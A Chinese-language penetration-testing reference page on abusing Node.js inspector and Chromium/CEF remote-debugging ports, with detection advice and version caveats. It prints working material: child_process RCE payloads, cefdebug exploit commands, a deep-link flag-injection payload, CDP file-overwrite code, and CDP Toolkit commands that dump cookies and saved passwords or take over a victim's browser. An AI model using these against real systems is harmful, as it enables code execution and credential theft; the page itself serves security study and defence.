# <span class="translation-source-anchor" id="node-inspectorcef-debug-abuse"></span>Node 检查器/CEF 调试滥用

{{#include ../../banners/hacktricks-training.md}}

历史上的实用示例包括 Multimaster 演练以及 CVE-2019-1414 Visual Studio Code 调试器攻击；应将它们视为特定版本的背景资料，而不要假定所有当前的 Electron 或 Chromium 目标都提供相同的原语。<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="basic-information"></span>基本信息

[文档说明](https://nodejs.org/learn/getting-started/debugging)：使用 `--inspect` 开关启动时，Node.js 进程会监听调试客户端的连接。**默认情况下**，它会在主机和端口 **`127.0.0.1:9229`** 上监听。每个进程还会分配一个**唯一**的 **UUID**。<sup>[[4]](#references)</sup>

检查器客户端必须知道并指定主机地址、端口和 UUID 才能连接。完整 URL 大致如下：`ws://127.0.0.1:9229/0f2c936f-b1cd-4ac9-aab3-f63b0f33d55e`。<sup>[[4]](#references)</sup>

> [!WARNING]
> 由于**调试器可以完全访问 Node.js 执行环境**，能够连接此端口的恶意行为者可能会以该 Node.js 进程的名义执行任意代码（**可能导致权限提升**）。<sup>[[4]](#references)</sup>

启动检查器有几种方式：<sup>[[4]](#references)</sup>

```bash
node --inspect app.js #Will run the inspector in port 9229
node --inspect=4444 app.js #Will run the inspector in port 4444
node --inspect=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
node --inspect-brk=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
# --inspect-brk also pauses at the start of the user script

node --inspect --inspect-port=0 app.js #Will run the inspector in a random port
# Note that using "--inspect-port" without "--inspect" or "--inspect-brk" won't run the inspector
```

启动经过检查的进程时，会显示类似如下内容：<sup>[[4]](#references)</sup>

```
Debugger ending on ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
For help, see: https://nodejs.org/en/docs/inspector
```

基于 **CEF**（**Chromium Embedded Framework**）的进程可以通过 `--remote-debugging-port=9222` 暴露调试器。这会通过 [**Chrome DevTools Protocol**](https://chromedevtools.github.io/devtools-protocol/) 暴露浏览器，而非 Node.js 检查器，因此默认情况下，基于 Node.js `process` 的载荷并不适用。<sup>[[2]](#references)[[5]](#references)</sup>

启动经过调试的浏览器时，会显示类似如下内容：<sup>[[2]](#references)[[5]](#references)</sup>

```
DevTools listening on ws://127.0.0.1:9222/devtools/browser/7d7aa9d9-7c61-4114-b4c6-fcf5c35b4369
```

### <span class="translation-source-anchor" id="enumerating-and-driving-a-cdp-endpoint"></span>枚举并操控 CDP 端点

HTTP 发现端点会区分**浏览器** WebSocket 和各个**目标**（标签页、工作线程、扩展程序等）的 WebSocket。查询 `/json/version` 获取浏览器端点，查询 `/json/list` 获取目标；随后即可通过 CDP 类似 JSON-RPC 的消息直接操控返回的 `webSocketDebuggerUrl` 值。<sup>[[5]](#references)</sup>

```bash
# Browser metadata and browser-level WebSocket
curl -s http://127.0.0.1:9222/json/version | jq

# Pages/workers and their target-level WebSockets
curl -s http://127.0.0.1:9222/json/list |
  jq '.[] | {id, type, title, url, webSocketDebuggerUrl}'

BROWSER_WS=$(curl -s http://127.0.0.1:9222/json/version | jq -r .webSocketDebuggerUrl)
PAGE_WS=$(curl -s http://127.0.0.1:9222/json/list | jq -r '[.[] | select(.type=="page")][0].webSocketDebuggerUrl')
```

例如，使用 `websocat "$BROWSER_WS"` 连接，并发送 `{"id":1,"method":"Target.getTargets"}` 或 `{"id":2,"method":"Storage.getCookies"}`。在页面目标上（`websocat "$PAGE_WS"`），`Runtime.evaluate` 会在相应的渲染进程中执行，而 `Page.captureScreenshot` 会返回经过 Base64 编码的屏幕截图。`document.cookie` 无法读取 `HttpOnly` Cookie， 而 `Storage.getCookies` 会向浏览器请求其 Cookie 存储区。<sup>[[5]](#references)</sup>

```json
{"id":3,"method":"Runtime.evaluate","params":{"expression":"({url:location.href,title:document.title,cookie:document.cookie})","returnByValue":true}}
{"id":4,"method":"Page.captureScreenshot","params":{"format":"png"}}
```

### 浏览器、WebSocket 与同源策略 <a href="#browsers-websockets-and-same-origin-policy" id="browsers-websockets-and-same-origin-policy"></a>

在 Web 浏览器中打开的网站可以在浏览器安全模型下发起 WebSocket 和 HTTP 请求。必须先建立**初始 HTTP 连接**，才能**获取唯一的调试器会话 ID**。**同源策略** **会阻止**网站建立**此 HTTP 连接**。为进一步防范[**DNS 重绑定攻击**](https://en.wikipedia.org/wiki/DNS_rebinding)**，** Node.js 会验证连接的 **“Host”标头**是否指定了**IP 地址**，或者 是否准确指定了 **`localhost`**。<sup>[[4]](#references)</sup>

> [!TIP]
> 这些**安全措施可防止攻击者利用检查器**，仅通过**发送 HTTP 请求**来执行代码（这可能通过利用 SSRF 漏洞实现）。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="starting-inspector-in-running-processes"></span>在运行中的进程中启动检查器

你可以向正在运行的 Node.js 进程发送**SIGUSR1 信号**，使其在默认端口**启动检查器**。不过请注意，你需要拥有足够的权限，因此这可能会授予你**对进程内信息的特权访问权限**，但不会直接提升权限。<sup>[[4]](#references)</sup>

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```

> [!TIP]
> 这在容器中很有用，因为使用 `--inspect` **关闭进程并启动新进程** **并不可行**，因为**容器**将会被 **随进程一起终止**。<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="connect-to-inspectordebugger"></span>连接到检查器/调试器

若要连接到**基于 Chromium 的浏览器**，可以分别在 Chrome 或 Edge 中访问 `chrome://inspect` 或 `edge://inspect` URL。点击“配置”按钮，确保**目标主机和端口**已正确列出。下图展示了一个远程代码执行（RCE）示例：<sup>[[2]](#references)[[4]](#references)</sup>

![随后会显示一个用于访问调试器的 URL，例如 ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d - 连接到检查器/调试器：若要连接到基于 Chromium 的浏览器，……](<../../images/image (674).png>)

使用**命令行**可以通过以下方式连接到调试器/检查器：<sup>[[2]](#references)[[4]](#references)</sup>

```bash
node inspect <ip>:<port>
node inspect 127.0.0.1:9229
# RCE example from debug console
debug> exec("process.mainModule.require('child_process').exec('/Applications/iTerm.app/Contents/MacOS/iTerm2')")
```

工具 [**https://github.com/taviso/cefdebug**](https://github.com/taviso/cefdebug)可以**查找**本地运行的检查器，并向其中**注入代码**。<sup>[[2]](#references)</sup>

```bash
#List possible vulnerable sockets
./cefdebug.exe
#Check if possibly vulnerable
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.version"
#Exploit it
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.mainModule.require('child_process').exec('calc')"
```

> [!TIP]
> 请注意，如果通过[**Chrome DevTools 协议**](https://chromedevtools.github.io/devtools-protocol/)连接到浏览器，**Node.js RCE 漏洞利用将不起作用**（你需要检查 API，找出有趣的操作 可以用它做的有趣事情）。<sup>[[2]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="rce-in-nodejs-debuggerinspector"></span>Node.js 调试器/检查器中的 RCE

> [!TIP]
> 如果你来到这里是想了解如何[**利用 Electron 中的 XSS 获取 RCE，请查看此页面。**](../../desktop-application-security/electron-desktop-apps/index.html)

当你可以**连接**到 Node **检查器**时，获取 **RCE** 的一些常见方法是使用类似这样的方式（看起来这在连接到 Chrome DevTools 协议时**不起作用**）：<sup>[[2]](#references)</sup>

```javascript
process.mainModule.require("child_process").exec("calc")
window.appshell.app.openURLInDefaultBrowser("c:/windows/system32/calc.exe")
require("child_process").spawnSync("calc.exe")
Browser.open(JSON.stringify({ url: "c:\\windows\\system32\\calc.exe" }))
```

## <span class="translation-source-anchor" id="chrome-devtools-protocol-payloads"></span>Chrome DevTools 协议载荷

你可以在此处查看 API：[https://chromedevtools.github.io/devtools-protocol/](https://chromedevtools.github.io/devtools-protocol/)。<sup>[[5]](#references)</sup>
本节仅列出我发现有人用来利用此协议的一些有趣方法。

### <span class="translation-source-anchor" id="chrome-136-default-profile-restriction"></span>Chrome 136+ 默认配置文件限制

从 **Chrome 136** 开始，当 `--remote-debugging-port` 和 `--remote-debugging-pipe` 指向**Chrome 默认数据目录**时，Chrome 会忽略这些参数。必须将该开关与非标准的 `--user-data-dir` 配合使用；该目录使用独立的加密密钥并隔离浏览器状态，因此无法通过简单的标志参数技术暴露用户通常使用的已认证配置文件。未经验证，不应假定这项 Chrome 特有限制也适用于旧版 Chrome、Chrome for Testing、Electron/CEF 应用或其他 Chromium 衍生产品。<sup>[[14]](#references)</sup>

```bash
# Valid current-Chrome debugging setup, but this is a new isolated profile
google-chrome --remote-debugging-port=9222 --user-data-dir=/tmp/chrome-cdp-lab
```

因此，看到一个当前运行的 Chrome 进程仅通过 `--remote-debugging-port` 启动，**并不能**证明 CDP 已处于活动状态。请确认监听器和 `/json/version`，并确定它实际使用的是哪个配置文件。<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="parameter-injection-via-deep-links"></span>通过深层链接注入参数

在 [**CVE-2021-38112**](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/) 案例中，Rhino Security 发现，某个基于 CEF 的应用在系统中**注册了自定义 UR**I（workspaces://index.html）它会接收完整 URI，然后**启动基于 CEF 的应**用，并使用部分根据该 URI 构造的配置。<sup>[[8]](#references)</sup>

研究发现，URI 参数经过 URL 解码后被用于启动基于 CEF 的应用，使用户能够在**命令行**中**注入** **标志 `--gpu-launcher`** 并执行任意操作。<sup>[[8]](#references)</sup>

因此，类似这样的载荷：

```
workspaces://anything%20--gpu-launcher=%22calc.exe%22@REGISTRATION_CODE
```

将会执行 calc.exe。<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-files"></span>覆盖文件

更改**下载文件的保存**文件夹，然后下载文件，以**覆盖**应用程序常用的**源代码**，替换成你的**恶意代码**。<sup>[[5]](#references)[[6]](#references)</sup>

```javascript
ws = new WebSocket(url) //URL of the chrome devtools service
ws.send(
  JSON.stringify({
    id: 42069,
    method: "Browser.setDownloadBehavior",
    params: {
      behavior: "allow",
      downloadPath: "/code/",
    },
  })
)
```

### <span class="translation-source-anchor" id="webdriver-rce-and-exfiltration"></span>WebDriver 远程代码执行与数据窃取

STAR Labs 展示了暴露的 WebDriver/CDP 服务可能导致任意文件读取和远程代码执行；在某些配置下，DNS 重绑定可以完成整个攻击链。<sup>[[9]](#references)</sup>

ChromeDriver 的 WebDriver 服务不同于 Chrome DevTools/CDP。其 [`goog:chromeOptions.binary` 功能](https://developer.chrome.com/docs/chromedriver/capabilities)用于选择为新会话启动的浏览器可执行文件。如果非特权调用方能够访问以 root 身份运行的 ChromeDriver 服务，并提交一个可执行文件路径由调用方控制的会话，那么该启动过程就可能越过服务的权限边界。`/sessions` 返回空值，并不能确定是否可以创建新会话。在判定该路径是否可用之前，请检查进程所有者、实际监听器的可达性、会话授权、可执行文件访问权限和隔离措施；仅凭进程名称或常用端口不足以得出结论。[Google 的安全指南](https://developer.chrome.com/docs/chromedriver/security-considerations)建议以非特权账户运行 ChromeDriver。被动枚举不应创建 WebDriver 会话。

有关浏览器自动化和 Chromium 安全问题的更多历史案例，请参阅 Counter WebDriver 分析，以及 Project Zero 的问题 773、1742 和 1944。<sup>[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)</sup>

### <span class="translation-source-anchor" id="enabling-cdp-inside-a-live-chromium-process"></span>在运行中的 Chromium 进程内启用 CDP

Chrome 对默认配置文件的限制只会阻止通过命令行启用 CDP。如果拥有足够权限，能够以同一用户身份操控浏览器进程， 原版 [**CDP-Enabler**](https://github.com/deathflamingo/CDP-Enabler) 和 Cobalt Strike 的 [**CDP-Enable-BOF**](https://github.com/kingofthenops/CDP-Enable-BOF) 会调用 Chromium 中未导出的 `content::DevToolsAgentHost::StartRemoteDebuggingServer`，在已经运行的 `chrome.exe` 或 `msedge.exe` 进程内启动远程调试服务器。因此，端点属于真实配置文件，并保留其标签页、扩展程序、Cookie 和已通过身份验证的状态。<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

对于普通的 x64 Chrome/Edge 进程，BOF 会查找浏览器窗口和已加载的 `chrome.dll`/`msedge.dll`，扫描远程 PE 中的掩码特征，分配存根和上下文块，暂时替换窗口过程， 并在浏览器的 **UI 线程**上分派最终调用。相关运行时输入包括 `StartRemoteDebuggingServer`、Chromium 的 `operator new`、`TCPServerSocketFactory::CreateForHttpServer` 和工厂 vtable。只要任一必需特征没有唯一匹配项，执行就会停止。<sup>[[15]](#references)[[16]](#references)</sup>

BOF 接受浏览器模式和可选端口。随后，其辅助脚本可以验证端点并收集 Cookie；`chrome-iso` 则是针对 Chrome Windows 进程隔离边界的独立路径。<sup>[[16]](#references)</sup>

```text
cdp-enable chrome
cdp-enable edge 9301
cdp-enable chrome-iso
python .\grab_cookies.py --port 9222 --output cookies.json
```

`chrome-iso` 路径仅使用对隔离进程具有查询权限的句柄。它会识别已安装的 `chrome.dll`，其 PE 映像大小与正在运行的进程相匹配，并从该本地映像解析符号， 然后利用 Chromium 的 `WindowImpl` 分派机制、同步 `WM_COPYDATA` 和现有映像中的 User32 钩子来访问 UI 线程。<sup>[[16]](#references)</sup>

> [!WARNING]
> 这是一种**入侵后操纵浏览器进程**的技术，并非绕过身份验证的网络攻击。它依赖具体的构建版本，因为相关 C++ 符号未导出，且可能在浏览器更新后发生变化。<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="refreshing-signatures-after-browser-updates"></span>浏览器更新后刷新特征

使用目标上安装的确切版本的 `chrome.dll` 或 `msedge.dll`，以及与之匹配的 PDB。Windows SDK 中的 `symchk.exe` 会下载符号；随后，仓库脚本会定位 `StartRemoteDebuggingServer`， 推导分配器/套接字工厂输入，或验证 BOF 中嵌入的每个特征。<sup>[[16]](#references)[[18]](#references)</sup>

```powershell
# Run from a directory containing the exact target DLL
& 'C:\Program Files (x86)\Windows Kits\10\Debuggers\x64\symchk.exe' /v chrome.dll /s 'srv*C:\symbols*https://chromium-browser-symsrv.commondatastorage.googleapis.com'
symchk /v /ocx edge-symchk.txt /s 'SRV*C:\symbols*https://msdl.microsoft.com/download/symbols' .\msedge.dll

python .\find_start_server.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll --validate-bof-signatures
```

如果结果为零个或多个匹配项，切勿用任意地址替代。如果已知的 `operator new` 或 `CreateForHttpServer` 模式变化过大，无法据此生成新的掩码，请使用 `pe_signature_finder.py` 配合 PDB 检查该符号，并推导出在目标模块中唯一的字节序列。<sup>[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="authenticated-browser-extraction-with-cdp-toolkit"></span>使用 CDP Toolkit 提取经过身份验证的浏览器数据

这种技术不会离线解密 App-Bound Encryption (ABE)，也不会移除设备绑定。相反，它将合法浏览器用作**解密预言机和经过身份验证的交互代理**：`Storage.getCookies`会向正在运行的浏览器请求其 Cookie 存储，而导航/屏幕录制工作流会将请求、存储、企业身份验证和设备绑定行为保留在受害者现有的浏览器中。<sup>[[17]](#references)[[18]](#references)</sup>

将环回 CDP 监听器经由操作员的跳板转发后，[**CDP Toolkit**](https://github.com/kingofthenops/CDP-toolkit)便可枚举并收集常见的数据产物。<sup>[[17]](#references)[[18]](#references)</sup>

```powershell
pip install -e .
cdptk discover --cdp-endpoint http://127.0.0.1:9222
cdptk tabs list --cdp-endpoint http://127.0.0.1:9222
cdptk cookies dump --cdp-endpoint http://127.0.0.1:9222 --out cookies.json
cdptk tabs screenshot 1 --cdp-endpoint http://127.0.0.1:9222 --out tab.png
cdptk history search azure --cdp-endpoint http://127.0.0.1:9222 --limit 50
cdptk bookmarks list --cdp-endpoint http://127.0.0.1:9222 --out bookmarks.json
cdptk saved-passwords list --cdp-endpoint http://127.0.0.1:9222
cdptk extensions list --cdp-endpoint http://127.0.0.1:9222
```

`discover`、`tabs list`、`cookies dump` 和 `tabs screenshot` 基本上是对 `/json/version`、目标列表、`Storage.getCookies` 和 `Page.captureScreenshot` 的封装。而历史记录、书签、扩展程序和密码元数据则需要一个临时的 `chrome://`/`edge://` WebUI 目标：工具包会等待界面渲染，检查其模型或 DOM，收集结果， 然后关闭该目标。<sup>[[17]](#references)[[18]](#references)</sup>

`saved-passwords dump` 更进一步：它会打开真实的已保存登录来源，将焦点置于凭据字段，通过 CDP 输入事件选择原生自动填充建议，并读取填入的值。来源/端口/路径必须与已保存密码的作用域高度匹配；可见模式是可靠的默认选择，因为建议弹窗属于浏览器原生界面。<sup>[[17]](#references)[[18]](#references)</sup>

进行实时交互时，`browser-takeover screencast`会传输画面帧并向真实目标发送输入（包括后台或屏幕外模式）。而`browser-takeover proxy`会在本地接受 HTTP 和 HTTPS `CONNECT` 请求，并通过隐藏的 Chrome 目标发起上游请求， 当隐藏目标不可用时，则回退到后台标签页；这会保留受害者的网络/身份验证上下文，但由于操作人员的浏览器会渲染返回的内容，因此对复杂的客户端应用程序而言，效果不够忠实。<sup>[[17]](#references)[[18]](#references)</sup>

进行检测时，不要只依赖`--remote-debugging-*`命令行遥测数据：还应关联针对浏览器进程的异常句柄和内存操作（`PROCESS_VM_OPERATION`、`PROCESS_VM_WRITE`、线程创建）、DLL 注入，以及由 Chrome/Edge 持有的异常环回监听套接字。<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="post-exploitation"></span>后渗透

在真实环境中，**攻陷**使用基于 Chromium 的浏览器的用户电脑后，过去常用的一种技术是重新启动浏览器并启用调试，然后转发环回端口。对于仍接受所选配置文件的产品/版本，这可能会暴露受害者的浏览状态；但 Chrome 136 及更高版本不会在默认数据目录上遵从此操作。<sup>[[7]](#references)[[14]](#references)</sup>

下方保留了原始重启命令，供较旧版本/特定版本的目标使用。第二条命令是当前 Chrome 支持的形式，但它会创建隔离配置文件，而不会重新打开受害者通常使用的已通过身份验证的状态。<sup>[[7]](#references)[[14]](#references)</sup>

```powershell
# Historical: verify whether the target actually honors it
Start-Process "Chrome" "--remote-debugging-port=9222 --restore-last-session"

# Current Chrome: CDP works, but against a new profile
Start-Process "Chrome" "--remote-debugging-port=9222 --user-data-dir=$env:TEMP\chrome-cdp"
```

有关 macOS 专用的 Chromium 重启、扩展和 CDP 技术，请参阅[macOS Chromium 注入](../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-chromium-injection.md)。



## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [HackTheBox - 多重主控（IppSec）](https://www.youtube.com/watch?v=iwR746pfTEc&t=6345s)
- [2] [taviso/cefdebug - CEF/Chromium 调试器检查与利用工具](https://github.com/taviso/cefdebug)
- [3] [CVE-2019-1414：通过 Chrome DevTools 调试器在 Visual Studio Code 中实现远程代码执行](https://iwantmore.pizza/posts/cve-2019-1414.html)
- [4] [Node.js 调试指南 - 入门](https://nodejs.org/learn/getting-started/debugging)
- [5] [Chrome DevTools 协议](https://chromedevtools.github.io/devtools-protocol/)
- [6] [corCTF 2021 题解 - saasme (Larry Yuan)](https://larry.science/post/corctf-2021/#saasme-2-solves)
- [7] [后渗透：滥用 Chrome 调试功能远程观察和控制浏览会话](https://embracethered.com/blog/posts/2020/chrome-spy-remote-control/)
- [8] [CVE-2021-38112：AWS WorkSpaces 远程代码执行](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/)
- [9] [你在跟我说话吗？- 通过 DNS 重绑定和 CDP 实现 WebDriver 远程代码执行 (STAR Labs)](https://starlabs.sg/blog/2021/04-you-talking-to-me/)
- [10] [反制 WebDriver - 从机器人到远程代码执行](https://medium.com/@knownsec404team/counter-webdriver-from-bot-to-rce-b5bfb309d148)
- [11] [Google Project Zero 问题 773（Chromium 错误跟踪器）](https://bugs.chromium.org/p/project-zero/issues/detail?id=773)
- [12] [Google Project Zero 问题 1742（Chromium 错误跟踪器）](https://bugs.chromium.org/p/project-zero/issues/detail?id=1742)
- [13] [Google Project Zero 问题 1944（Chromium 错误跟踪器）](https://bugs.chromium.org/p/project-zero/issues/detail?id=1944)
- [14] [改进安全性的远程调试开关变更 - Chrome 开发者](https://developer.chrome.com/blog/remote-debugging-port)
- [15] [将 CDP 注入正在运行的 Edge 浏览器：深入了解运行时浏览器检测](https://deathflamingo.com/blog/cdp_enabler/)
- [16] [kingofthenops/CDP-Enable-BOF](https://github.com/kingofthenops/CDP-Enable-BOF)
- [17] [kingofthenops/CDP-toolkit](https://github.com/kingofthenops/CDP-toolkit)
- [18] [SpecterOps - Cookie 怪物归来](https://specterops.io/blog/2026/08/13/chrome-devtools-protocol-cookie-theft/)
{{#include ../../banners/hacktricks-training.md}}
